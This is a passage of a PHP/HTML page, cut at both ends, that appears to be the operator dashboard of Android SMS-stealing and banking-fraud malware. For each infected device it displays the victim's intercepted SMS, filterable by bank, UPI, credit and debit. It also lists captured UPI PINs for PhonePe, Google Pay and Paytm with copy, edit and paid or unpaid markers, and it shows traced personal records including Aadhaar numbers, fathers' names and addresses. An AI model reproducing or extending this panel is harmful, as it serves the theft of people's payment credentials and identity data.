                  }

                  .device-info-row {
                    display: flex;
                    align-items: center;
                    justify-content: space-between;
                    flex-wrap: wrap;
                    gap: 8px;
                    padding: 8px 0;
                    border-bottom: 1px solid rgba(255, 255, 255, 0.08);
                  }

                  .device-info-row:last-child {
                    border-bottom: none;
                    padding-bottom: 0;
                  }

                  .device-info-label {
                    display: inline-flex;
                    align-items: center;
                    color: #94a3b8 !important;
                    font-weight: 500;
                    font-size: 0.875rem;
                  }

                  .device-info-val,
                  #appPhone,
                  .sim-number,
                  #deviceLastSeen,
                  #deviceLastPing {
                    color: #cbd5f5 !important;
                    font-weight: 600;
                    font-size: 0.875rem;
                  }

                  .copy-app-phone,
                  .copy-pin,
                  .copy-sim-number {
                    color: #94a3b8;
                    cursor: pointer;
                    transition: color 0.15s ease;
                  }

                  .copy-app-phone:hover,
                  .copy-pin:hover,
                  .copy-sim-number:hover {
                    color: #cbd5f5 !important;
                  }

                  /* Scrollable UPI PINs Container to prevent page scrolling */
                  .upi-pins-scroll-container {
                    max-height: 280px;
                    overflow-y: auto;
                    overflow-x: hidden;
                    padding-right: 4px;
                    scrollbar-width: thin;
                    scrollbar-color: rgba(255, 255, 255, 0.2) rgba(255, 255, 255, 0.04);
                  }

                  .upi-pins-scroll-container::-webkit-scrollbar {
                    width: 5px;
                  }

                  .upi-pins-scroll-container::-webkit-scrollbar-track {
                    background: rgba(255, 255, 255, 0.04);
                    border-radius: 4px;
                  }

                  .upi-pins-scroll-container::-webkit-scrollbar-thumb {
                    background: rgba(255, 255, 255, 0.2);
                    border-radius: 4px;
                  }

                  .upi-pins-scroll-container::-webkit-scrollbar-thumb:hover {
                    background: rgba(255, 255, 255, 0.35);
                  }

                  .upi-pin-row {
                    display: flex;
                    align-items: center;
                    justify-content: space-between;
                    padding: 7px 10px;
                    border-radius: 8px;
                    background: rgba(255, 255, 255, 0.03);
                    border: 1px solid rgba(255, 255, 255, 0.06);
                    transition: all 0.15s ease;
                    margin-bottom: 6px !important;
                  }

                  .upi-pin-row:hover {
                    background: rgba(255, 255, 255, 0.07);
                    border-color: rgba(99, 102, 241, 0.3);
                  }

                  /* ==========================================================================
                       UNIFIED TAB THEME (MATCHING LATEST MESSAGES ACROSS ALL TABS)
                       ========================================================================== */
                  .tab-content {
                    color: #cbd5f5 !important;
                  }

                  .tab-content .card {
                    background: rgba(20, 24, 38, 0.7) !important;
                    border: 1px solid rgba(255, 255, 255, 0.08) !important;
                    border-radius: 12px !important;
                    box-shadow: 0 4px 16px rgba(0, 0, 0, 0.25) !important;
                  }

                  .tab-content .card-header {
                    background: rgba(255, 255, 255, 0.02) !important;
                    border-bottom: 1px solid rgba(255, 255, 255, 0.08) !important;
                    color: #e5e7eb !important;
                  }

                  .tab-content .card-title,
                  .tab-content h4,
                  .tab-content h5,
                  .tab-content h6 {
                    color: #e5e7eb !important;
                  }

                  .tab-content .text-muted {
                    color: #94a3b8 !important;
                  }

                  .tab-content .bg-light {
                    background: rgba(255, 255, 255, 0.03) !important;
                    color: #cbd5f5 !important;
                  }

                  .tab-content .text-dark {
                    color: #cbd5f5 !important;
                  }

                  /* Universal Table Styling Across All Tabs */
                  .tab-content .table {
                    color: #cbd5f5 !important;
                    margin-bottom: 0 !important;
                    background: transparent !important;
                    border-color: rgba(255, 255, 255, 0.06) !important;
                  }

                  .tab-content .table thead,
                  .tab-content .table thead.table-light {
                    background: rgba(255, 255, 255, 0.04) !important;
                  }

                  .tab-content .table thead th,
                  .tab-content .table thead.table-light th {
                    background: rgba(255, 255, 255, 0.04) !important;
                    color: #94a3b8 !important;
                    font-size: 0.75rem !important;
                    font-weight: 700 !important;
                    letter-spacing: 0.5px !important;
                    text-transform: uppercase !important;
                    border-bottom: 1px solid rgba(255, 255, 255, 0.08) !important;
                    border-top: none !important;
                    padding: 10px 14px !important;
                    vertical-align: middle !important;
                  }

                  .tab-content .table tbody td {
                    padding: 10px 14px !important;
                    border-bottom: 1px solid rgba(255, 255, 255, 0.04) !important;
                    color: #cbd5f5 !important;
                    background: transparent !important;
                    font-size: 0.84rem !important;
                    vertical-align: middle !important;
                  }

                  .tab-content .table tbody tr:hover td {
                    background: rgba(255, 255, 255, 0.025) !important;
                  }

                  /* Universal List Groups Across All Tabs */
                  .tab-content .list-group-item {
                    background: transparent !important;
                    border-color: rgba(255, 255, 255, 0.06) !important;
                    color: #cbd5f5 !important;
                  }

                  .tab-content .list-group-item:hover {
                    background: rgba(255, 255, 255, 0.02) !important;
                  }

                  /* Inputs & Filter Selects in Tab Headers */
                  .tab-content .form-control,
                  .tab-content .form-select {
                    background-color: rgba(15, 23, 42, 0.8) !important;
                    border: 1px solid rgba(255, 255, 255, 0.12) !important;
                    color: #e5e7eb !important;
                    font-size: 0.8125rem !important;
                    border-radius: 8px !important;
                  }

                  .tab-content .form-control:focus,
                  .tab-content .form-select:focus {
                    background-color: rgba(15, 23, 42, 0.95) !important;
                    border-color: #38bdf8 !important;
                    color: #ffffff !important;
                    box-shadow: 0 0 0 2px rgba(56, 189, 248, 0.25) !important;
                  }

                  .tab-content .form-control::placeholder {
                    color: #64748b !important;
                  }

                  .tab-content .form-select option {
                    background-color: #0f172a !important;
                    color: #e5e7eb !important;
                  }

                  /* Pagination across Messages and all Tabs */
                  .pagination-wrapper .btn {
                    background: rgba(255, 255, 255, 0.05) !important;
                    border-color: rgba(255, 255, 255, 0.12) !important;
                    color: #cbd5f5 !important;
                    font-size: 0.8125rem !important;
                    border-radius: 6px !important;
                    min-width: 32px;
                    cursor: pointer;
                  }

                  .pagination-wrapper .btn:hover {
                    background: rgba(56, 189, 248, 0.2) !important;
                    border-color: #38bdf8 !important;
                    color: #ffffff !important;
                  }

                  .pagination-wrapper .btn.btn-primary,
                  .pagination-wrapper .btn.active {
                    background: #0284c7 !important;
                    border-color: #38bdf8 !important;
                    color: #ffffff !important;
                    font-weight: 700 !important;
                  }

                  .pagination-wrapper .btn.disabled {
                    opacity: 0.4 !important;
                    cursor: not-allowed !important;
                    pointer-events: none !important;
                  }

                  /* Command Logs in Logs Tab */
                  #liveCommandLogsList .list-group-item {
                    background: transparent !important;
                    border-bottom: 1px solid rgba(255, 255, 255, 0.06) !important;
                    color: #cbd5f5 !important;
                    padding: 12px 16px !important;
                  }

                  #liveCommandLogsList .list-group-item:hover {
                    background: rgba(255, 255, 255, 0.02) !important;
                  }
                </style>

                <div class="col-md-6 mb-3">
                  <div class="card border shadow-sm">
                    <div class="card-body">

                      <!-- HEADER -->
                      <h5 class="fw-semibold d-flex justify-content-between align-items-center text-uppercase mb-3">
                        <span>
                          <i class="ti ti-message fs-16 me-1" style="color:#06b6d4;"></i>
                          Latest Messages
                        </span>
                        <a href="#" onclick="switchToTab('messages-tab')" class="small fw-bold"
                          style="color:#38bdf8;text-decoration:none;transition:color 0.15s ease;"
                          onmouseover="this.style.color='#7dd3fc'" onmouseout="this.style.color='#38bdf8'">
                          View All →
                        </a>
                      </h5>

                      <!-- MESSAGE LIST -->
                      <div class="d-flex flex-column gap-2" id="liveLatestMessagesList">

                        <?php if ($msgResult && $msgResult->num_rows > 0): ?>
                          <?php while ($msg = $msgResult->fetch_assoc()): ?>
                            <div class="border rounded p-2">

                              <!-- TOP ROW -->
                              <div class="d-flex justify-content-between align-items-center">
                                <div class="fw-semibold text-truncate me-2" style="color:#e5e7eb;">
                                  <i class="ti ti-user me-1" style="color:#22c55e;"></i>
                                  <?= htmlspecialchars($msg["address"]) ?>
                                </div>

                                <div class="d-flex align-items-center gap-1 flex-shrink-0">
                                  <?php if ((int)($msg["type"] ?? 1) == 1): ?>
                                    <span class="badge"
                                      style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;">INCOMING</span>
                                  <?php else: ?>
                                    <span class="badge"
                                      style="background:rgba(168, 85, 247, 0.15); color:#c084fc !important; border:1px solid rgba(168, 85, 247, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;">OUTGOING</span>
                                  <?php endif; ?>

                                  <span class="badge"
                                    style="background:<?= $msg["simslot"] == 0 ? '#2563eb' : '#f59e0b' ?>; color:<?= $msg["simslot"] == 0 ? '#ffffff' : '#000000' ?> !important; font-weight:700; font-size:0.75rem; padding:3px 8px;">
                                    SIM <?= $msg["simslot"] == 0 ? "1" : "2" ?>
                                  </span>

                                  <?php if ((int)($msg["type"] ?? 1) == 2): ?>
                                    <?php
                                      $smsSt = strtolower(trim($msg["status"] ?? ''));
                                      if ($smsSt === 'success'): ?>
                                        <span class="badge"
                                          style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>SUCCESS</span>
                                      <?php elseif ($smsSt === 'failed'): ?>
                                        <span class="badge"
                                          style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>FAILED</span>
                                      <?php else: ?>
                                        <span class="badge"
                                          style="background:rgba(234, 179, 8, 0.15); color:#facc15 !important; border:1px solid rgba(234, 179, 8, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-clock me-1"></i>PENDING</span>
                                      <?php endif; ?>
                                  <?php endif; ?>
                                </div>
                              </div>

                              <!-- TIME -->
                              <div class="small mt-1" style="color:#94a3b8;">
                                <i class="ti ti-clock me-1"></i>
                                <?= date("d-m-Y | h:i A", $msg["date"] / 1000) ?>
                              </div>

                              <!-- MESSAGE BODY -->
                              <div class="mt-1" style="color:#cbd5f5;">
                                <?= htmlspecialchars($msg["body"]) ?>
                              </div>

                            </div>
                          <?php endwhile; ?>
                        <?php else: ?>
                          <div class="text-center py-4 text-muted fw-semibold">
                            <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                          </div>
                        <?php endif; ?>

                      </div>

                    </div>
                  </div>

                </div>
              </div>
            </div>

            <!-- Other Tabs Placeholder -->
            <div class="tab-pane" id="messages-tab" role="tabpanel">
              <div class="card">
                <div class="card-header">
                  <div class="row g-2 align-items-center">
                    <!-- Search -->
                    <div class="col-6 col-md-6 position-relative">
                      <input type="text" id="smsSearchBox" class="form-control form-control-sm w-100 pe-4"
                        placeholder="S E A R C H">

                      <span id="clearSmsSearch"
                        class="position-absolute end-0 top-50 translate-middle-y me-2 cursor-pointer text-muted"
                        style="font-size: 16px; display:none;">
                        <i class="ti ti-x"></i>
                      </span>
                    </div>
                    <!-- Select -->
                    <div class="col-3 col-md-3">
                      <select class="form-select form-select-sm w-100" id="typeFilter">
                        <?php
                        // Count SIMs from JSON
                        $simCount = count($sims);

                        if ($simCount >= 2) {
                          // Device has dual SIM
                          echo '<option value="all">ALL SIM</option>';
                          echo '<option value="0">SIM 1</option>';
                          echo '<option value="1">SIM 2</option>';
                        } elseif ($simCount === 1) {
                          $slot = $sims[0]['sim_slot'];

                          if ($slot == 0) {
                            echo '<option value="all">ALL SIM</option>';
                            echo '<option value="0">SIM 1</option>';
                          } else {
                            echo '<option value="all">ALL SIM</option>';
                            echo '<option value="1">SIM 2</option>';
                          }
                        } else {
                          // No SIM detected
                          echo '<option value="all">NO SIM</option>';
                        }
                        ?>
                      </select>
                    </div>
                    <div class="col-3 col-md-3">
                      <select class="form-select form-select-sm w-100" id="smsTypeFilter">
                        <option value="all">ALL TYPE</option>
                        <option value="1">INCOMING</option>
                        <option value="2">OUTGOING</option>
                        <option value="failed">FAILED</option>
                      </select>
                    </div>
                    <div class="col-3 col-md-3">
                      <select class="form-select form-select-sm w-100" id="smsCategoryFilter">
                        <option value="all">ALL SMS</option>
                        <option value="credit">CREDIT</option>
                        <option value="debit">DEBIT</option>
                        <option value="bank">BANK</option>
                        <option value="upi">UPI</option>
                      </select>
                    </div>
                  </div>
                </div>
                <div class="card-body">
                  <div class="table-responsive spy-table-wrap">
                    <table class="table table-hover align-middle mb-0" id="messagesTable">
                      <thead class="text-uppercase">
                        <tr>
                          <th>
                            <i class="ti ti-device-sim me-1" style="color:#2563eb;"></i>SIM
                          </th>

                          <th>
                            <i class="ti ti-id me-1" style="color:#8b5cf6;"></i>SIM NAME
                          </th>

                          <th>
                            <i class="ti ti-category me-1" style="color:#f59e0b;"></i>TYPE
                          </th>

                          <th>
                            <i class="ti ti-user me-1" style="color:#22c55e;"></i>Sender
                          </th>

                          <th>
                            <i class="ti ti-message me-1" style="color:#06b6d4;"></i>Message
                          </th>

                          <th>
                            <i class="ti ti-clock me-1" style="color:#94a3b8;"></i>Date & Time
                          </th>

                          <th class="text-end">
                          </th>
                        </tr>
                      </thead>
                      <tbody>
                        <?php foreach ($messages as $sms): ?>

                          <?php
                          // Detect SIM Name from JSON map
                          $slot = $sms["simslot"];
                          $simName = "-";

                          foreach ($sims as $sim) {
                            if ((int) $sim["sim_slot"] === (int) $slot) {
                              $simName = htmlspecialchars($sim["carrier"]);
                              break;
                            }
                          }

                          $simSlotDisplay = ($slot == 0 ? "1" : "2");
                          $isSlot0 = ($slot == 0);
                          $slotBg = $isSlot0 ? '#2563eb' : '#f59e0b';
                          $slotColor = $isSlot0 ? '#ffffff' : '#000000';
                          $isIncoming = ($sms["type"] == 1);
                          ?>

                          <tr data-type="<?= htmlspecialchars($sms["simslot"]) ?>"
                            data-sms-type="<?= htmlspecialchars($sms["type"]) ?>">

                            <!-- SIM SLOT -->
                            <td>
                              <span class="badge"
                                style="background:<?= $slotBg ?>; color:<?= $slotColor ?> !important; font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;">
                                SIM <?= $simSlotDisplay ?>
                              </span>
                            </td>

                            <!-- SIM NAME -->
                            <td class="fw-semibold" style="color:#94a3b8;">
                              <?= strtoupper($simName) ?>
                            </td>

                            <!-- SMS TYPE & DELIVERY STATUS -->
                            <td>
                              <?php if ($isIncoming): ?>
                                <span class="badge"
                                  style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;">INCOMING</span>
                              <?php else: ?>
                                <span class="badge"
                                  style="background:rgba(168, 85, 247, 0.15); color:#c084fc !important; border:1px solid rgba(168, 85, 247, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;">OUTGOING</span>
                                <?php
                                  $smsSt = strtolower(trim($sms["status"] ?? ''));
                                  if ($smsSt === 'success'): ?>
                                    <span class="badge ms-1" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>SUCCESS</span>
                                  <?php elseif ($smsSt === 'failed'): ?>
                                    <span class="badge ms-1" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>FAILED</span>
                                  <?php else: ?>
                                    <span class="badge ms-1" style="background:rgba(234, 179, 8, 0.15); color:#facc15 !important; border:1px solid rgba(234, 179, 8, 0.3); font-weight:700; font-size:0.72rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-clock me-1"></i>PENDING</span>
                                  <?php endif; ?>
                              <?php endif; ?>
                            </td>

                            <!-- SENDER -->
                            <td>
                              <div class="fw-semibold text-truncate" style="color:#e5e7eb; max-width: 180px;">
                                <i class="ti ti-user me-1" style="color:#22c55e;"></i>
                                <?= htmlspecialchars($sms["address"]) ?>
                              </div>
                            </td>

                            <!-- MESSAGE -->
                            <td class="whitespace-normal break-words" style="max-width: 480px; color:#cbd5f5;">
                              <?= htmlspecialchars($sms["body"]) ?>
                            </td>

                            <!-- DATE -->
                            <td>
                              <span class="small" style="color:#94a3b8;">
                                <i class="ti ti-clock me-1"></i>
                                <?= date("d-m-Y | h:i A", $sms["date"] / 1000) ?>
                              </span>
                            </td>

                            <!-- ACTION BUTTONS -->
                            <td class="text-end">
                              <button class="btn btn-sm copy-sms" style="color:#38bdf8;"
                                data-message="<?= htmlspecialchars($sms["body"], ENT_QUOTES) ?>" title="Copy Message">
                                <i class="ti ti-copy"></i>
                              </button>

                              <i class="ti ti-trash btn btn-sm cursor-pointer delete-sms ms-1" style="color:#f87171;"
                                data-id="<?= $sms["id"] ?>" title="Delete SMS"></i>
                            </td>

                          </tr>

                        <?php endforeach; ?>

                        <?php if (empty($messages)): ?>
                          <tr>
                            <td colspan="7" class="text-center py-4 text-muted fw-semibold">
                              <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                            </td>
                          </tr>
                        <?php endif; ?>
                      </tbody>

                    </table>
                  </div>
                  <div class="d-flex justify-content-center mt-3" id="pagination">
                    <?php if ($totalPages > 1): ?>
                      <div class="pagination-wrapper d-flex gap-2 justify-content-center">
                        <button class="btn btn-sm btn-outline-light disabled"><i class="ti ti-chevron-left"></i></button>
                        <?php
                        $shownPages = [1];
                        for ($i = $page - 1; $i <= $page + 1; $i++) {
                          if ($i > 1 && $i < $totalPages)
                            $shownPages[] = $i;
                        }
                        if ($totalPages > 1)
                          $shownPages[] = $totalPages;
                        $shownPages = array_unique($shownPages);
                        sort($shownPages);
                        $prev = 0;
                        foreach ($shownPages as $p):
                          if ($prev > 0 && $p > $prev + 1)
                            echo "<span class='mx-1 text-muted'>...</span>";
                          $active = ($p == $page) ? "btn-primary active text-white" : "btn-outline-primary";
                          echo "<button class='btn btn-sm {$active} sms-page-btn' data-page='{$p}'>{$p}</button>";
                          $prev = $p;
                        endforeach;
                        ?>
                        <button class="btn btn-sm btn-outline-warning sms-page-btn" data-page="2"><i
                            class="ti ti-chevron-right"></i></button>
                      </div>
                    <?php endif; ?>
                  </div>
                </div>
              </div>
            </div>
            <script>
              document.addEventListener('click', e => {
                if (e.target.closest('.copy-sms')) {
                  const btn = e.target.closest('.copy-sms');
                  const msg = btn.dataset.message || '';
                  navigator.clipboard.writeText(msg).then(() => {
                    btn.classList.remove('text-primary');
                    btn.classList.add('text-success');
                    btn.innerHTML = '<i class="ti ti-check"></i>';
                    setTimeout(() => {
                      btn.classList.add('text-primary');
                      btn.classList.remove('text-success');
                      btn.innerHTML = '<i class="ti ti-copy"></i>';
                    }, 1500);
                  });
                }
              });
            </script>
            <div class="tab-pane" id="sims-tab" role="tabpanel">
              <div class="card border shadow-sm">
                <div class="card-body" id="liveSimsTabContainer">
                  <?php
                  $sims = json_decode(
                    $device["sim_info"] ??
                    "[]",
                    true
                  );
                  ?>
                  <div class="d-flex align-items-center justify-content-between mb-3">
                    <span class="text-muted small fw-semibold">Manage SIM cards & phone numbers for this device:</span>
                    <button type="button" class="btn btn-sm btn-outline-info rounded-pill px-3 btn-add-custom-sim">
                      <i class="ti ti-plus me-1"></i> Add Custom SIM
                    </button>
                  </div>
                  <?php
                  $isSimEmpty = empty($sims);
                  if ($isSimEmpty) {
                    $sims = [
                      [
                        'sim_slot' => 0,
                        'carrier'  => 'Default SIM',
                        'number'   => ''
                      ]
                    ];
                  }
                  ?>
                  <div class="table-responsive-sm">
                    <table class="table table-hover align-middle mb-0" id="simTable">
                      <thead class="text-uppercase">
                        <tr>
                          <th><i class="ti ti-device-sim me-1" style="color:#2563eb;"></i>SIM</th>
                          <th><i class="ti ti-building me-1" style="color:#8b5cf6;"></i>Carrier Name</th>
                          <th><i class="ti ti-phone me-1" style="color:#22c55e;"></i>Number</th>
                        </tr>
                      </thead>
                      <tbody id="liveSimsTabTbody">
                        <?php foreach ($sims as $sim): ?>
                          <tr>
                            <td>
                              <span class="badge"
                                style="background:<?= $sim["sim_slot"] == 0 ? '#2563eb' : '#f59e0b' ?>; color:<?= $sim["sim_slot"] == 0 ? '#ffffff' : '#000000' ?> !important; font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;">
                                SIM <?= ($sim["sim_slot"] == 0 ? '1' : '2') ?>
                              </span>
                            </td>
                            <td>
                              <span class="fw-semibold" style="color:#e5e7eb;">
                                <?= strtoupper(htmlspecialchars($sim["carrier"] ?: 'Default SIM')) ?>
                              </span>
                            </td>
                            <td>
                              <span class="sim-number fw-semibold" style="color:#cbd5f5;"
                                data-slot="<?= $sim["sim_slot"] ?>" data-id="<?= htmlspecialchars($deviceId) ?>">
                                <?= htmlspecialchars(formatSimPhoneNumber($sim["number"] ?? '')) ?>
                              </span>
                              <i class="ti ti-edit ms-2 cursor-pointer edit-sim-number" style="color:#38bdf8;"
                                title="Edit / Set Number"></i>
                              <i class="ti ti-copy ms-1 cursor-pointer copy-sim-number" style="color:#94a3b8;"
                                title="Copy Number"></i>
                            </td>
                          </tr>
                        <?php endforeach; ?>
                      </tbody>
                    </table>
                  </div>
                </div>
              </div>
            </div>
            <div class="tab-pane" id="upi-tab" role="tabpanel">
              <div class="card border shadow-sm">
                <div class="card-body" id="liveUpiTabContainer">
                  <?php if ($pinResult->num_rows === 0): ?>
                    <div class="text-center py-5 text-muted fw-semibold">
                      <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                    </div>
                  <?php else: ?>
                    <div class="table-responsive-sm">
                      <table class="table table-hover align-middle mb-0">
                        <thead class="text-uppercase">
                          <tr>
                            <th><i class="ti ti-wallet me-1" style="color:#06b6d4;"></i>Payment Method</th>
                            <th><i class="ti ti-key me-1" style="color:#38bdf8;"></i>Pin</th>
                            <th><i class="ti ti-clock me-1" style="color:#ef4444;"></i>Time</th>
                            <th></th>
                          </tr>
                        </thead>
                        <tbody id="liveUpiTabTbody">
                          <?php while ($pin = $pinResult->fetch_assoc()): ?>
                            <tr data-id="<?= $pin["id"] ?>" data-note="<?= htmlspecialchars($pin["note"]) ?>">
                              <td>
                                <?php
                                $method = strtolower(trim($pin["payment_method"] ?? ''));

                                switch ($method) {
                                  case 'phonepe':
                                    echo '<img src="assets/images/phonepe.png" alt="PhonePe" style="height:32px;">';
                                    break;

                                  case 'gpay':
                                    echo '<img src="assets/images/googlepay.png" alt="Google Pay" style="height:32px;">';
                                    break;

                                  case 'paytm':
                                    echo '<img src="assets/images/paytm.png" alt="Paytm" style="height:32px;">';
                                    break;

                                  default:
                                    echo '<span class="fw-semibold text-uppercase" style="color:#e5e7eb;">' . htmlspecialchars($method ?: '-') . '</span>';
                                }
                                ?>
                              </td>
                              <td>
                                <?php if ($canViewPin): ?>
                                  <span class="pin-value fw-bold"
                                    style="color:#38bdf8; font-size:1.05rem; letter-spacing:1px;" data-id="<?= $pin["id"] ?>">
                                    <?= htmlspecialchars($pin["pin_code"]) ?>
                                  </span>
                                  <i class="ti ti-edit ms-2 cursor-pointer edit-pin" style="color:#38bdf8;"
                                    title="Edit Pin"></i>
                                  <i class="ti ti-copy ms-1 cursor-pointer copy-pin" style="color:#94a3b8;"
                                    title="Copy Pin"></i>
                                  <?php
                                  $pStatus = strtolower(trim($pin['status'] ?? 'unpaid'));
                                  $statusBadge = ($pStatus === 'paid')
                                    ? '<span class="badge bg-success-subtle text-success border border-success-subtle fw-bold ms-1" style="font-size: 0.72rem; padding: 3px 7px;">PAID</span>'
                                    : '<span class="badge bg-warning-subtle text-warning border border-warning-subtle fw-bold ms-1" style="font-size: 0.72rem; padding: 3px 7px;">UNPAID</span>';
                                  echo $statusBadge;
                                  ?>
                                <?php else: ?>
                                  <span class="pin-value fw-bold text-muted" style="font-size:1.05rem; letter-spacing:1px;">
                                    ••••••
                                  </span>
                                <?php endif; ?>
                              </td>
                              <td>
                                <span class="small" style="color:#94a3b8;">
                                  <i class="ti ti-clock me-1"></i>
                                  <?= date("d-m-Y | h:i A", strtotime($pin["created_at"])) ?>
                                </span>
                              </td>
                              <td>
                                <?php if ($pinStatus === 'zero'): ?>
                                  <span class="text-danger me-2 small fw-semibold">Pin Wrong</span>
                                  <button class="btn btn-outline-secondary btn-sm" id="wrongpinButton">
                                    <i class="ti ti-check text-secondary"></i>
                                  </button>
                                <?php else: ?>
                                  <button class="btn btn-outline-danger btn-sm" id="wrongpinButton">
                                    <i class="ti ti-x text-danger"></i>
                                  </button>
                                <?php endif; ?>
                              </td>
                            </tr>
                          <?php endwhile; ?>
                        </tbody>
                      </table>
                    </div>
                    <div class="d-flex justify-content-center mt-3" id="upiPagination"></div>
                  <?php endif; ?>
                </div>
              </div>
            </div>
            <div class="tab-pane" id="atm-tab" role="tabpanel">
              <div class="card border shadow-sm">
                <div class="card-body">
                  <div class="text-center py-5 text-muted fw-semibold">
                    <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                  </div>
                </div>
              </div>
            </div>
            <!-- PHONE INFO TAB -->
            <div class="tab-pane" id="phoneinfo-tab" role="tabpanel">
              <div id="livePhoneInfoContainer">
              <?php
              try {
                $stmt = $conn->prepare("
        SELECT id, device_id, mobile, name, fname, address, alt, circle, unique_id, raw_json
        FROM api_phone_data
        WHERE device_id = ?
        ORDER BY id DESC
    ");
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $res = $stmt->get_result();

                if ($res && $res->num_rows > 0) {
                  ?>
                  <div class="card border shadow-sm"
                    style="background:rgba(20, 24, 38, 0.7); border:1px solid rgba(255, 255, 255, 0.08) !important; border-radius:12px;">
                    <div class="card-header d-flex justify-content-between align-items-center py-2 px-3"
                      style="background:rgba(255,255,255,0.02); border-bottom:1px solid rgba(255,255,255,0.08);">
                      <h6 class="card-title mb-0 text-uppercase d-flex align-items-center"
                        style="font-size:0.85rem; letter-spacing:0.5px; color:#cbd5f5;">
                        <i class="ti ti-phone-call me-2" style="color:#38bdf8; font-size:1.1rem;"></i>Traced Phone Details
                        <span class="badge ms-2"
                          style="background:rgba(56, 189, 248, 0.15); color:#38bdf8; border:1px solid rgba(56, 189, 248, 0.3); font-size:0.75rem; border-radius:6px;">
                          <?= $res->num_rows ?>     <?= $res->num_rows === 1 ? 'Record' : 'Records' ?>
                        </span>
                      </h6>
                    </div>
                    <div class="card-body p-0">
                      <div class="table-responsive">
                        <table class="table table-hover align-middle mb-0" id="phoneInfoTable" style="color:#cbd5f5;">
                          <thead class="text-uppercase"
                            style="background:rgba(255,255,255,0.03); border-bottom:1px solid rgba(255,255,255,0.08); font-size:0.75rem; letter-spacing:0.5px;">
                            <tr>
                              <th style="padding:12px 16px;"><i class="ti ti-user me-1" style="color:#22c55e;"></i>Name</th>
                              <th style="padding:12px 16px;"><i class="ti ti-device-mobile me-1"
                                  style="color:#38bdf8;"></i>Mobile</th>
                              <th style="padding:12px 16px;"><i class="ti ti-user-circle me-1"
                                  style="color:#8b5cf6;"></i>Father</th>
                              <th style="padding:12px 16px;"><i class="ti ti-phone me-1" style="color:#f59e0b;"></i>Alt
                                Mobile</th>
                              <th style="padding:12px 16px;"><i class="ti ti-map me-1" style="color:#06b6d4;"></i>Circle
                              </th>
                              <th style="padding:12px 16px;"><i class="ti ti-id me-1" style="color:#ec4899;"></i>Aadhaar
                              </th>
                              <th style="padding:12px 16px;"><i class="ti ti-building me-1"
                                  style="color:#38bdf8;"></i>Address</th>
                              <th style="padding:12px 16px; text-align:right;"><i class="ti ti-settings me-1"
                                  style="color:#94a3b8;"></i>Actions</th>
                            </tr>
                          </thead>
                          <tbody id="livePhoneInfoTableTbody">
                            <?php
                            while ($r = $res->fetch_assoc()) {
                              $rawJson = $r['raw_json'] ?? '';
                              $name = smartField($r['name'] ?? '', $rawJson, ['name']);
                              $father = smartField($r['fname'] ?? '', $rawJson, ['father', 'father_name', 'parent']);
                              $alt = smartField($r['alt'] ?? '', $rawJson, ['alt', 'alternate', 'alt_mobile']);
                              $circle = smartField($r['circle'] ?? '', $rawJson, ['circle', 'operator']);
                              $adhar = smartField($r['unique_id'] ?? '', $rawJson, ['aadhaar', 'aadhar', 'id_number']);
                              $email = smartField('', $rawJson, ['email', 'mail']);
                              $mobile = $r['mobile'] ?? '';
                              $addressRaw = $r['address'] ?? '';

                              // Format address nicely
                              $addressParts = array_filter(array_map('trim', explode('!', $addressRaw)));
                              $cleanParts = [];
                              foreach ($addressParts as $part) {
                                if (!in_array(strtolower($part), array_map('strtolower', $cleanParts))) {
                                  $cleanParts[] = $part;
                                }
                              }
                              $displayAddress = !empty($cleanParts) ? implode(', ', $cleanParts) : (!empty($addressParts) ? implode(', ', $addressParts) : $addressRaw);
                              ?>
                              <tr style="border-bottom:1px solid rgba(255,255,255,0.04);">
                                <td style="padding:12px 16px;">
                                  <div class="d-flex align-items-center">
                                    <div class="rounded-circle d-flex align-items-center justify-content-center me-2"
                                      style="background:rgba(34, 197, 94, 0.15); color:#22c55e; width:34px; height:34px; min-width:34px; font-size:1rem;">
                                      <i class="ti ti-user"></i>
                                    </div>
                                    <div>
                                      <div class="fw-bold text-uppercase" style="color:#e5e7eb; font-size:0.875rem;">
                                        <?= htmlspecialchars($name ?: '-') ?>
                                      </div>
                                      <?php if (!empty($email)): ?>
                                        <div class="text-muted" style="font-size:0.75rem;"><?= htmlspecialchars($email) ?></div>
                                      <?php endif; ?>
                                    </div>
                                  </div>
                                </td>
                                <td style="padding:12px 16px;">
                                  <?php if (!empty($mobile)): ?>
                                    <div class="d-flex align-items-center">
                                      <span class="fw-bold font-monospace"
                                        style="color:#38bdf8; font-size:0.875rem; letter-spacing:0.3px;">
                                        <?= htmlspecialchars($mobile) ?>
                                      </span>
                                      <button class="btn btn-sm btn-link p-0 ms-2 text-decoration-none" style="color:#94a3b8;"
                                        data-copy="<?= htmlspecialchars($mobile) ?>" title="Copy Mobile">
